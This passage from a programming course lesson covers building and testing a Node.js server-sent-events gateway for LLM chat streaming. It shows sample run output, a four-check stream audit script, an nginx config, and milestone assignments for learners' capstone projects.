<p>Real output of <code>node chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs</code> (single run on macOS arm64, Node v26.8.1):</p>
<div class="out">[Case 1 - OpenAI SSE] HTTP=200 | events={"meta":1,"delta":15,"done":1,"error":0} | TTFT=59ms | total=265ms | spread=72% | usage={"inputTokens":5,"outputTokens":18} | keyLeaked=false
[Case 2 - Anthropic SSE + post-header pings] HTTP=200 | pings=3 | events={"meta":1,"delta":16,"done":1,"error":0} | TTFT=236ms | usage={"inputTokens":14,"outputTokens":19}
[Case 3 - 3-lane + Zod strict] syncIntent=DAT_PHONG (stream=false, used=15) | badJson=502:INVALID_MODEL_OUTPUT | nightly=503:BACKGROUND_AI_DISABLED | strict=400:unrecognized_keys (llmAdded=0)
[Case 4 - Pre-header 429] HTTP=429 | retryAfter=1 | code=UPSTREAM_RATE_LIMIT
[Case 5 - SSE Injection defense] doneEvents=1 | forgedDone=false | keptNewlines=true
[Case 6 - Mid-stream cancel (2 SDKs)] OA: status=stopped uiError=null kept="bước_1 bước_2 bước_3 bước_4 bước_5" llmAborted=true billed=10 | AN: status=stopped uiError=null llmAborted=true billed=10
[Case 7 - Anti Cancel-to-Bypass-Quota] #1:aborted(used=26) -&gt; #2:aborted(used=52) -&gt; #3:aborted(used=78) -&gt; #4:aborted(used=104) -&gt; #5:HTTP_429(DAILY_QUOTA_EXCEEDED)
[Case 8 - Admission + Timeout + maxChars] secondStream=429:TOO_MANY_USER_STREAMS | timeout=STREAM_TIMEOUT(llmAborted=true) | maxChars=MAX_CHARS_EXCEEDED(kept=140&lt;=140,llmAborted=true) | activeStreams=0 | activeHeartbeats=0</div>

<div class="callout warn"><p><strong>Reading the numbers &amp; architectural trade-offs in Part 1:</strong></p><ul>
  <li><strong>Where <code>billed=10</code> (Case 6) and <code>used=26/52/78/104</code> (Case 7) come from:</strong> The local mock estimates tokens as <code>Math.ceil(chars / 4)</code>. In Case 6, input <code>"dai"</code> (3 chars → <code>1</code> token) + 5 streamed deltas (<code>"bước_1 ... bước_5 "</code> = 35 chars → <code>9</code> tokens) = <code>10</code> tokens. In Case 7, input <code>"dai ".repeat(12)</code> (48 chars → <code>12</code> tokens) + 8 deltas (56 chars → <code>14</code> tokens) = <code>26</code> tokens per turn; after 4 turns <code>used=104</code> crosses <code>dailyTokenCap=100</code>, so turn <code>#5</code> gets HTTP <code>429</code>. Real LLM APIs use model-specific tokenizers whose counts will differ — always read the provider's <code>usage</code> field when available and only fall back to estimates on early abort.</li>
  <li><strong>Heartbeat <code>: ping</code> limitation &amp; trade-off:</strong> Because Part 1 awaits upstream headers (<code>await create()</code> / <code>await s.withResponse()</code>) <em>before</em> calling <code>res.flushHeaders()</code> and starting <code>: ping</code>, pre-header errors return clean HTTP <code>429</code> JSON + <code>Retry-After</code> — but <code>: ping</code> only protects silence <em>after</em> upstream sends its HTTP 200 header (notice <code>srvSlowPrefill</code> sends HTTP 200 + <code>message_start</code> right away before pausing 230 ms). If upstream stays silent for &gt;125 s (the default) <em>before</em> returning HTTP headers, Cloudflare will still cut with HTTP 524. If you must survive longer pre-header stalls, accept the opposite trade-off: call <code>res.flushHeaders()</code> and start <code>: ping</code> <em>before</em> opening upstream, and translate any upstream <code>429</code>/<code>401</code> into an SSE <code>event: error</code> frame instead of HTTP 429 + <code>Retry-After</code>. Also notice the heartbeat stays active (idle-aware via <code>lastWriteAt</code>) until <code>finally</code> rather than stopping after the first delta, so it also protects mid-stream pauses such as extended thinking or tool calls.</li>
  <li><strong>Keeping test flags out of production Zod:</strong> Notice <code>AssistBodySchema</code> contains only the 4 real client fields — <code>simulate429</code>, <code>slowPrefill</code>, and <code>customHardTimeoutMs</code> never enter the production schema or client request body. Test fault injection lives strictly inside <code>testHarnessHook</code> (or gated behind <code>NODE_ENV === 'test'</code>), so Zod <code>.strict()</code> blocks clients from forging <code>simulate429</code> or overriding <code>hardTimeoutMs</code> in production.</li>
  <li><strong>Malformed JSON in <code>classify_sync</code>:</strong> Both <code>classify_sync</code> and <code>chat_stream</code> share the daily quota ledger, and <code>JSON.parse()</code> is wrapped in <code>try/catch</code> to return HTTP <code>502 INVALID_MODEL_OUTPUT</code> instead of crashing with HTTP 500; enforcing strict model output schemas is solved in <a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">Chapter 4</a>.</li>
</ul></div>

<h4>Part 2: Automated 4-Check Stream Audit Suite (UTF-8 Parser, StreamAccumulator, Proxy Buffering &amp; Turn Race)</h4>
<pre><code class="language-javascript">// chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs
// REFERENCE SOLUTION PART 2: Stream Audit Suite — 4 automated CI checks for Chapter 3
// Audit A: WHATWG SSE parser surviving 7B &amp; 1B TCP slices on accented Vietnamese UTF-8 (Lesson 3.2)
// Audit B: StreamAccumulator state machine (COMPLETED / TRUNCATED / INCOMPLETE / GUARD_ABORTED) (Lesson 3.2)
// Audit C: Fake-stream detector on a simulated Node proxy (buffered vs unbuffered vs Direct; NOT real nginx) (Lessons 3.1 &amp; 3.3)
// Audit D: turnId race guard preventing Turn 1 tokens from leaking into Turn 2 (Lessons 3.1 &amp; 3.4)
import http from 'node:http';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 15000);
safetyTimer.unref();

const viSample = 'Phòng B201 mở cửa từ 07:00 đến 21:00 — ưu tiên đồ án SWP391!';
const longReply = Array.from({ length: 24 }, (_, i) =&gt; &#96;từ_&#36;{i + 1}&#96;).join(' ');

const srvLlm = await batLlmGia({
  port: 18925,
  kichBan: {
    treDauMs: 35,
    treMs: 14,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('turn1')) return Array.from({ length: 25 }, (_, i) =&gt; &#96;A101_&#36;{i + 1}&#96;).join(' ');
      if (u.includes('turn2')) return 'Phòng B201 còn trống ca chiều.';
      if (u.includes('cat-ngan')) return 'Phòng B201 mở cửa từ 07:00 đến 21:00, nhớ mang thẻ sinh viên FPTU khi nhận chìa khoá.';
      if (u.includes('dai')) return longReply;
      return viSample;
    },
  },
});

// --- Audit A: WHATWG SSE parser resilient to arbitrary chunk boundaries (1B, 7B) ---
function createSseFrameParser({ maxBufferBytes = 64 * 1024, onEvent, onComment }) {
  const dec = new TextDecoder('utf-8');
  let buffer = '';
  const feed = (chunkBytes) =&gt; {
    buffer += dec.decode(chunkBytes, { stream: true }).replace(/&#92;r&#92;n/g, '&#92;n');
    if (Buffer.byteLength(buffer, 'utf8') &gt; maxBufferBytes) throw new Error('SSE_BUFFER_OVERFLOW');
    let idx;
    while ((idx = buffer.indexOf('&#92;n&#92;n')) !== -1) {
      const rawFrame = buffer.slice(0, idx);
      buffer = buffer.slice(idx + 2);
      if (!rawFrame.trim()) continue;
      if (rawFrame.startsWith(':')) {
        onComment?.(rawFrame.slice(1).trim());
        continue;
      }
      let event = 'message';
      const dataLines = [];
      for (const line of rawFrame.split('&#92;n')) {
        if (line.startsWith(':')) continue;
        if (line.startsWith('event:')) event = line.slice(6).trim();
        else if (line.startsWith('data:')) dataLines.push(line.slice(5).replace(/^ /, ''));
      }
      if (dataLines.length) onEvent({ event, data: dataLines.join('&#92;n') });
    }
  };
  const flush = () =&gt; {
    const tail = dec.decode();
    if (tail) buffer += tail;
  };
  return { feed, flush };
}

function testSlicedSse(fullBuf, sliceBytes) {
  let text = '';
  let events = 0;
  let sawDone = false;
  let parseErrors = 0;
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      events++;
      if (data === '[DONE]') {
        sawDone = true;
        return;
      }
      try {
        text += JSON.parse(data).choices?.[0]?.delta?.content ?? '';
      } catch {
        parseErrors++;
      }
    },
  });
  for (let i = 0; i &lt; fullBuf.length; i += sliceBytes) parser.feed(fullBuf.subarray(i, i + sliceBytes));
  parser.flush();
  return {
    sliceBytes,
    chunks: Math.ceil(fullBuf.length / sliceBytes),
    events,
    sawDone,
    parseErrors,
    utf8Corrupted: text.includes('&#92;uFFFD'),
    exactMatch: text === viSample,
  };
}

// --- Audit B: StreamAccumulator state machine ---
async function runStreamAccumulator(url, body, { maxChars = 500 } = {}) {
  const ac = new AbortController();
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify(body),
    signal: ac.signal,
  });
  let text = '';
  let finishReason = null;
  let sawDone = false;
  let status = 'INCOMPLETE_STREAM';
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      if (data === '[DONE]') {
        sawDone = true;
        return;
      }
      const parsed = JSON.parse(data);
      const ch = parsed.choices?.[0];
      const d = ch?.delta?.content ?? '';
      if (d) {
        if (text.length + d.length &gt; maxChars) {
          status = 'GUARD_ABORTED';
          ac.abort('MAX_CHARS');
          return;
        }
        text += d;
      }
      if (ch?.finish_reason) finishReason = ch.finish_reason;
    },
  });
  try {
    for await (const chunk of res.body) {
      parser.feed(chunk);
      if (ac.signal.aborted) break;
    }
    parser.flush();
  } catch {
    // AbortError from maxChars or abrupt TCP drop
  }
  if (status !== 'GUARD_ABORTED') {
    if (sawDone &amp;&amp; finishReason === 'stop') status = 'COMPLETED';
    else if (sawDone &amp;&amp; finishReason === 'length') status = 'TRUNCATED_MAX_TOKENS';
    else status = 'INCOMPLETE_STREAM';
  }
  return { status, saveToHistory: status === 'COMPLETED', finishReason, sawDone, chars: text.length };
}

// Mock server simulating abrupt mid-stream TCP close (no finish_reason, no [DONE]) for Audit B
const srvDropTcp = http.createServer(async (_req, res) =&gt; {
  res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8' });
  res.write(&#96;data: &#36;{JSON.stringify({ choices: [{ delta: { content: 'Phòng B201 ' }, finish_reason: null }] })}&#92;n&#92;n&#96;);
  await new Promise((r) =&gt; setTimeout(r, 15));
  res.write(&#96;data: &#36;{JSON.stringify({ choices: [{ delta: { content: 'đang mở' }, finish_reason: null }] })}&#92;n&#92;n&#96;);
  // Close immediately without terminal event
  res.end();
});
await new Promise((r) =&gt; srvDropTcp.listen(18926, '127.0.0.1', r));

// Simulated local Node proxy for Audit C (NOT real nginx):
// Switches buffered vs unbuffered behavior by URL (/proxy-buffer-on vs /proxy-no-buffer) strictly to prove Spread% measurement,
// NOT to prove nginx honors X-Accel-Buffering (verify real nginx yourself with curl -N).
const srvProxy = http.createServer(async (req, res) =&gt; {
  const simNoBuffer = req.url === '/proxy-no-buffer';
  const up = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'dai' }] }),
  });
  res.writeHead(200, {
    'content-type': 'text/event-stream; charset=utf-8',
    'x-accel-buffering': simNoBuffer ? 'no' : 'yes',
  });
  if (!simNoBuffer) {
    // Simulates a proxy buffering the entire response in RAM before flushing at once
    const all = Buffer.from(await up.arrayBuffer());
    res.end(all);
  } else {
    res.flushHeaders();
    for await (const ch of up.body) res.write(ch);
    res.end();
  }
});
await new Promise((r) =&gt; srvProxy.listen(18927, '127.0.0.1', r));

async function measureStreamingRoute(url, body) {
  const t0 = performance.now();
  const res = await fetch(url, body ? { method: 'POST', headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' }, body: JSON.stringify(body) } : {});
  const times = [];
  const parser = createSseFrameParser({
    onEvent: ({ data }) =&gt; {
      if (data === '[DONE]') return;
      const d = JSON.parse(data).choices?.[0]?.delta?.content;
      if (d) times.push(performance.now() - t0);
    },
  });
  for await (const ch of res.body) parser.feed(ch);
  parser.flush();
  const totalMs = Math.round(performance.now() - t0);
  const firstMs = Math.round(times[0] ?? totalMs);
  const spreadPct = times.length &gt;= 2 &amp;&amp; totalMs &gt; 0 ? Math.round(((times.at(-1) - times[0]) / totalMs) * 100) : 0;
  const verdict = spreadPct &gt;= 40 ? 'REAL_STREAMING' : 'FAKE_OR_BUFFERED_STREAM';
  return { firstMs, totalMs, deltas: times.length, spreadPct, verdict };
}

const checks = [];
try {
  // === AUDIT A ===
  const rawRes = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
    body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'vi' }] }),
  });
  const fullBuf = Buffer.from(await rawRes.arrayBuffer());
  const s7 = testSlicedSse(fullBuf, 7);
  const s1 = testSlicedSse(fullBuf, 1);
  const passA = s7.exactMatch &amp;&amp; s1.exactMatch &amp;&amp; !s7.utf8Corrupted &amp;&amp; !s1.utf8Corrupted &amp;&amp; s7.parseErrors === 0 &amp;&amp; s1.parseErrors === 0;
  checks.push(['Audit A (UTF-8 7B &amp; 1B SSE Parser)', passA]);
  console.log(
    &#96;[Audit A] 7B(&#36;{s7.chunks} chunks): exact=&#36;{s7.exactMatch} err=&#36;{s7.parseErrors} | 1B(&#36;{s1.chunks} chunks): exact=&#36;{s1.exactMatch} err=&#36;{s1.parseErrors} =&gt; &#36;{passA ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT B ===
  const b1 = await runStreamAccumulator(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'vi' }],
  });
  const b2 = await runStreamAccumulator(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    max_tokens: 8,
    messages: [{ role: 'user', content: 'cat-ngan' }],
  });
  const b3 = await runStreamAccumulator('http://127.0.0.1:18926/drop', {});
  const b4 = await runStreamAccumulator(
    &#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;,
    { model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: 'dai' }] },
    { maxChars: 35 }
  );
  const passB =
    b1.status === 'COMPLETED' &amp;&amp;
    b1.saveToHistory &amp;&amp;
    b2.status === 'TRUNCATED_MAX_TOKENS' &amp;&amp;
    !b2.saveToHistory &amp;&amp;
    b3.status === 'INCOMPLETE_STREAM' &amp;&amp;
    !b3.saveToHistory &amp;&amp;
    b4.status === 'GUARD_ABORTED' &amp;&amp;
    !b4.saveToHistory;
  checks.push(['Audit B (StreamAccumulator 4 states)', passB]);
  console.log(
    &#96;[Audit B] normal=&#36;{b1.status}(save=&#36;{b1.saveToHistory}) | cut=&#36;{b2.status}(save=&#36;{b2.saveToHistory}) | drop=&#36;{b3.status}(save=&#36;{b3.saveToHistory}) | guard=&#36;{b4.status}(save=&#36;{b4.saveToHistory}) =&gt; &#36;{passB ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT C ===
  const cBufOn = await measureStreamingRoute('http://127.0.0.1:18927/proxy-buffer-on');
  const cNoBuf = await measureStreamingRoute('http://127.0.0.1:18927/proxy-no-buffer');
  const cDirect = await measureStreamingRoute(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
    model: 'MODEL_TOT',
    stream: true,
    messages: [{ role: 'user', content: 'dai' }],
  });
  const passC =
    cBufOn.verdict === 'FAKE_OR_BUFFERED_STREAM' &amp;&amp;
    cNoBuf.verdict === 'REAL_STREAMING' &amp;&amp;
    cDirect.verdict === 'REAL_STREAMING';
  checks.push(['Audit C (Fake-Stream &amp; Proxy Buffering)', passC]);
  console.log(
    &#96;[Audit C] SimBufferON: first=&#36;{cBufOn.firstMs}ms spread=&#36;{cBufOn.spreadPct}% (&#36;{cBufOn.verdict}) | SimNoBuffer: first=&#36;{cNoBuf.firstMs}ms spread=&#36;{cNoBuf.spreadPct}% (&#36;{cNoBuf.verdict}) | Direct: first=&#36;{cDirect.firstMs}ms spread=&#36;{cDirect.spreadPct}% (&#36;{cDirect.verdict}) =&gt; &#36;{passC ? '[PASS]' : '[FAIL]'}&#96;
  );

  // === AUDIT D: turnId race guard (Turn 2 supersedes Turn 1) ===
  let activeTurnId = 0;
  let activeAc = null;
  let uiText = '';
  const startTurn = async (prompt) =&gt; {
    activeAc?.abort('SUPERSEDED');
    const myTurn = ++activeTurnId;
    const ac = new AbortController();
    activeAc = ac;
    uiText = '';
    try {
      const res = await fetch(&#96;&#36;{srvLlm.baseURLOpenAI}/chat/completions&#96;, {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: 'Bearer sk-demo' },
        body: JSON.stringify({ model: 'MODEL_TOT', stream: true, messages: [{ role: 'user', content: prompt }] }),
        signal: ac.signal,
      });
      const parser = createSseFrameParser({
        onEvent: ({ data }) =&gt; {
          if (data === '[DONE]' || myTurn !== activeTurnId) return;
          const d = JSON.parse(data).choices?.[0]?.delta?.content ?? '';
          uiText += d;
        },
      });
      for await (const ch of res.body) {
        if (myTurn !== activeTurnId) break;
        parser.feed(ch);
      }
    } catch {
      // Turn 1 aborted by Turn 2
    }
  };
  const logIndexBeforeTurn1 = srvLlm.nhatKy.length;
  const p1 = startTurn('turn1');
  await new Promise((r) =&gt; setTimeout(r, 95));
  const p2 = startTurn('turn2');
  await Promise.all([p1, p2]);
  await new Promise((r) =&gt; setTimeout(r, 60));
  const turn1Aborted = srvLlm.nhatKy[logIndexBeforeTurn1]?.huy === true;
  const leakedTurn1 = uiText.includes('A101_');
  const passD = turn1Aborted &amp;&amp; !leakedTurn1 &amp;&amp; uiText.includes('B201');
  checks.push(['Audit D (turnId Race Guard)', passD]);
  console.log(
    &#96;[Audit D] turn1Aborted=&#36;{turn1Aborted} | leakedTurn1=&#36;{leakedTurn1} | finalUiText="&#36;{uiText}" =&gt; &#36;{passD ? '[PASS]' : '[FAIL]'}&#96;
  );

  const passed = checks.filter(([, ok]) =&gt; ok).length;
  console.log(&#96;=== STREAM AUDIT SUMMARY: &#36;{passed}/&#36;{checks.length} [PASS] ===&#96;);
} finally {
  await new Promise((r) =&gt; {
    srvDropTcp.closeAllConnections?.();
    srvDropTcp.close(r);
  });
  await new Promise((r) =&gt; {
    srvProxy.closeAllConnections?.();
    srvProxy.close(r);
  });
  await srvLlm.dong();
}</code></pre>

<p>Real output of <code>node chay/llm-3-5-lab/03-giai-stream-audit-suite.mjs</code> (single run on macOS arm64, Node v26.8.1):</p>
<div class="out">[Audit A] 7B(410 chunks): exact=true err=0 | 1B(2869 chunks): exact=true err=0 =&gt; [PASS]
[Audit B] normal=COMPLETED(save=true) | cut=TRUNCATED_MAX_TOKENS(save=false) | drop=INCOMPLETE_STREAM(save=false) | guard=GUARD_ABORTED(save=false) =&gt; [PASS]
[Audit C] SimBufferON: first=419ms spread=0% (FAKE_OR_BUFFERED_STREAM) | SimNoBuffer: first=40ms spread=86% (REAL_STREAMING) | Direct: first=39ms spread=87% (REAL_STREAMING) =&gt; [PASS]
[Audit D] turn1Aborted=true | leakedTurn1=false | finalUiText="Phòng B201 còn trống ca chiều." =&gt; [PASS]
=== STREAM AUDIT SUMMARY: 4/4 [PASS] ===</div>

<p><strong>Deploying to your own VPS with real API keys and nginx</strong> (illustrative configuration — <em>not</em> executed in this lesson; Audit C above uses a self-written Node proxy switching buffered vs. unbuffered behavior by URL purely to verify how <code>Spread%</code> measures buffering, and does <strong>not</strong> prove that nginx honors <code>X-Accel-Buffering</code>. After deploying behind real nginx, always verify live unbuffered delivery yourself with <code>curl -N -X POST https://your-domain/api/labflow/assist -H "Content-Type: application/json" -d '{"studentId":"SE180101","mode":"chat_stream","message":"hi"}'</code> and watch chunks print line by line):</p>
<pre><code class="language-text"># /etc/nginx/conf.d/labflow-ai.conf (dedicated AI streaming location)
location /api/labflow/assist {
    proxy_pass http://127.0.0.1:4000;
    proxy_http_version 1.1;
    proxy_set_header Connection "";
    proxy_buffering off;               # Do not buffer SSE chunks
    proxy_cache off;
    gzip off;                          # Avoid gzip holding chunks until buffer fills
    proxy_ignore_client_abort off;     # This is nginx's default; write explicitly so nobody sets it to on
    proxy_read_timeout 120s;           # Max silence between two reads (pairs with : ping only if pings fire periodically during idle gaps)
}
# Backend env (never hardcode keys or expose them to the browser):
# OPENAI_API_KEY=...  ANTHROPIC_API_KEY=...  LLM_MODEL_CHAT=...  LLM_MODEL_FAST=...
# ENABLE_BACKGROUND_AI=false</code></pre>

<h3>🚀 Stretch challenges (for learners who want to go deeper)</h3>
<ul>
  <li><strong>Add a Slow-Read attacker test to Part 1:</strong> Create a raw <code>http.request</code> client that calls <code>res.pause()</code> after reading the first <code>meta</code> event and holds the socket open without draining. Lower Express socket <code>highWaterMark</code> or send larger test chunks and verify <code>writeSseWithTimeout()</code> triggers <code>SLOW_CLIENT_TIMEOUT</code>, aborts upstream (<code>llmAborted=true</code>), and frees both admission slots and heartbeats.</li>
  <li><strong>Measure ITL p95 and expose stream telemetry headers/logs:</strong> Extend Part 1's <code>finally</code> block to log structured JSON telemetry per stream (<code>ttftMs</code>, <code>itlP95Ms</code>, <code>spreadPct</code>, <code>exitReason</code>, <code>billedTokens</code> — without logging raw student messages or secrets) so you can feed metrics straight into dashboards covered in <a href="/courses/observability-monitoring">Observability &amp; Monitoring</a>.</li>
  <li><strong>Test graceful server shutdown mid-stream:</strong> In a copy of <code>02-giai-labflow-sprint3.mjs</code>, trigger <code>shutdownAbort.abort('SIGTERM')</code> 100 ms into a long stream and verify the client receives <code>event: error</code> with <code>code: "SERVER_SHUTDOWN"</code>, upstream terminates immediately, and partial tokens are still accounted for in <code>finally</code>.</li>
</ul>

<h3>🛠 Project Milestone 3: Upgrade your chosen capstone with Chapter 3 Streaming SSE &amp; End-to-End Cancellation</h3>
<p>This milestone builds directly on <strong>the capstone topic you registered in <a href="/courses/llm-apps/learn?lessonSlug=llm-0-8-bat-dau-tai-day">Lesson 0.8</a>, scaffolded in <a href="/courses/llm-apps/learn?lessonSlug=llm-0-3-lab">Milestone 0</a>, hardened in <a href="/courses/llm-apps/learn?lessonSlug=llm-1-5-lab">Milestone 1</a>, and governed in <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Milestone 2</a></strong>. Apply all five Sprint 3 streaming layers to your domain:</p>

<table>
  <thead>
    <tr><th>Capstone topic (from Lesson 0.8)</th><th>What you upgrade in Project Milestone 3</th></tr>
  </thead>
  <tbody>
    <tr><td>1. LabFlow Assistant (default)</td><td>Add <code>POST /api/labflow/assist</code> with 3 lanes (<code>chat_stream</code> SSE, <code>classify_sync</code> JSON, default-OFF <code>nightly_digest</code>), dual-SDK JSON-safe SSE relay, prefill <code>: ping</code> heartbeats, <code>res.on('close')</code> + <code>AbortSignal.any()</code> cancellation, <code>finally</code> quota billing, and the 4-check Stream Audit Suite.</td></tr>
    <tr><td>2. Technical Helpdesk Assistant</td><td>Stream troubleshooting replies progressively via SSE while keeping ticket-severity classification on a fast non-streaming JSON lane; protect against SSE injection from pasted stack traces containing blank lines; cancel upstream generation when agents switch tickets (<code>turnId</code> guard).</td></tr>
    <tr><td>3. Study &amp; Exam Prep Tutor</td><td>Stream step-by-step hints over SSE with prefill heartbeats during complex problem reasoning; stop generation cleanly on Stop button while preserving hints already shown; enforce per-student concurrency caps and <code>finally</code> quota accounting before exam-week traffic spikes.</td></tr>
    <tr><td>4. Clinic / Restaurant Booking Bot</td><td>Keep slot-availability lookup/classification non-streaming while streaming conversational booking guidance; guard against runaway replies via <code>maxChars</code>; use <code>StreamAccumulator</code> so truncated or interrupted answers are never saved as confirmed booking messages.</td></tr>
    <tr><td>5. Meeting Summarizer &amp; Action Extractor</td><td>Stream long meeting summaries over SSE with <code>: ping</code> heartbeats to avoid Cloudflare 524 timeouts on large transcripts; keep nightly recap digests locked OFF by default behind an explicit env flag; prove 100% Vietnamese UTF-8 integrity under 1-byte slicing.</td></tr>
    <tr><td>6. Your self-chosen topic</td><td>Implement all 5 Sprint 3 layers (3-lane router + Zod <code>.strict()</code>, zero-buffer dual-SDK JSON-safe SSE relay + <code>: ping</code>, end-to-end <code>res.on('close')</code> + <code>AbortSignal.any()</code> cancellation, concurrency + <code>finally</code> quota billing, and the 4-check Stream Audit Suite).</td></tr>
  </tbody>
</table>

<p><strong>Deliverables to commit in your capstone repo for Project Milestone 3:</strong></p>
<ol>
  <li><code>src/ai/streaming-gateway.mjs</code> (or <code>.ts</code>) — your Milestone 3 Streaming Gateway (adapted from <code>02-giai-labflow-sprint3.mjs</code>) and <code>scripts/stream-audit.mjs</code> (or <code>tests/stream-audit.mjs</code>, adapted from <code>03-giai-stream-audit-suite.mjs</code>) passing all 8 gateway cases and <code>4/4 [PASS]</code> locally with <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>.</li>
  <li><code>docs/milestone-3-streaming-sse.md</code> — a concise architecture &amp; measurement note documenting: (a) which endpoints use SSE vs. sync JSON vs. default-OFF background jobs, (b) your unified SSE event schema and injection + client XSS defense, (c) your nginx config (<code>deploy/nginx-ai-streaming.conf</code>: <code>proxy_buffering off</code>, explicit <code>proxy_ignore_client_abort off</code>) plus heartbeat strategy, (d) how you bill cancelled streams inside <code>finally</code>, and (e) <strong>two mandatory real-model numbers measured against a live LLM API (never the mock server): real <code>TTFT</code> (ms) and real <code>Spread%</code></strong> (plus a <code>curl -N</code> check if deployed behind nginx).</li>
</ol>

<div class="callout ok"><p><strong>🎯 Done when (Project Milestone 3):</strong></p><ul><li><code>src/ai/streaming-gateway.mjs</code> and <code>scripts/stream-audit.mjs</code> are committed, interactive chat streams progressively (<code>Spread% &gt;= 40%</code>) over JSON-encoded SSE on both OpenAI and Anthropic, <code>classify_sync</code> bills quota and returns HTTP <code>502</code> on broken JSON, and background jobs default to HTTP 503.</li><li>Post-header pauses emit idle-aware <code>: ping</code> heartbeats, pre-header upstream <code>429</code> returns HTTP 429 JSON with <code>Retry-After</code>, production Zod <code>.strict()</code> contains zero test flags, and embedded <code>&#92;n&#92;nevent: done</code> yields <code>forgedDone=false</code>.</li><li>Client Stop, hard timeout, and <code>maxChars</code> all abort upstream (<code>llmAborted=true</code>), keep partial text cleanly without UI errors, bill quota inside <code>finally</code> (blocking repeated aborts with HTTP 429), and release every slot and timer (<code>activeStreams=0</code>, <code>activeHeartbeats=0</code>).</li><li>The 4-check Stream Audit Suite prints <code>4/4 [PASS]</code> (including 1-byte Vietnamese UTF-8 slicing), and <code>docs/milestone-3-streaming-sse.md</code> is committed with <strong>real-model <code>TTFT</code> and <code>Spread%</code></strong> measured against a live API.</li></ul></div>

<p>See how Milestone 3 builds on Milestones 0–2 and leads into the rest of the course (aligned with the <a href="/roadmap/ai-engineer">AI Engineer roadmap</a> and <a href="/roadmap/backend">Backend roadmap</a>):</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0–2</span><div class="lz-nbody"><div class="lz-ntitle">Milestones 0–2 (Done) — Gateway, Resilient Chat Core &amp; Prompt/Eval Engine</div><div class="lz-nsub">Dual-API adapter, rolling history, circuit breaker, versioned 5-zone prompts, audited few-shot bank, CoT Leak Guard &amp; CI Release Gate (<a href="/courses/llm-apps/learn?lessonSlug=llm-0-3-lab">Lab 0</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-1-5-lab">Lab 1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-2-5-lab">Lab 2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Milestone 3 (Current) — Streaming SSE Gateway &amp; End-to-End Cancellation</div><div class="lz-nsub">3-lane routing, zero-buffer dual-SDK SSE relay, prefill heartbeats, SSE injection defense, <code>res.on('close')</code> + <code>AbortSignal.any()</code>, <code>finally</code> quota billing &amp; 4-check Audit Suite. Next up: <a href="/courses/llm-apps/learn?lessonSlug=llm-3-6-quiz">Chapter 3 Quiz</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4–5</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 4–5 — Structured Output &amp; Tool Calling</div><div class="lz-nsub">Force strict JSON schemas (<a href="/courses/llm-apps/learn?lessonSlug=llm-4-1-vi-sao-structured">4.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-4-2-json-schema">4.2</a>) and let the model safely invoke room-lookup/database tools (<a href="/courses/llm-apps/learn?lessonSlug=llm-5-1-tool-la-gi">5.1</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6–10</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 6–10 — Cost Caps, Safety &amp; Production Stacks</div><div class="lz-nsub">Daily cost caps (<a href="/courses/llm-apps/learn?lessonSlug=llm-6-2-uoc-luong-chi-phi">6.2</a>), layered prompt-injection defenses (<a href="/courses/llm-apps/learn?lessonSlug=llm-7-2-phong-thu">7.2</a>), full Node + React chat UI (<a href="/courses/llm-apps/learn?lessonSlug=llm-8-1-backend-node">8.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-2-frontend-stream">8.2</a>), Python/FastAPI <code>StreamingResponse</code> (<a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">9.1</a>, and later in <a href="/courses/fastapi">FastAPI</a>), plus background queues (<a href="/courses/background-jobs">Queues &amp; Background Jobs</a>) and Capstone (<a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">10.2</a>).</div></div></div>
</div>

<h3>🏢 How teams do this at work</h3>
<ul>
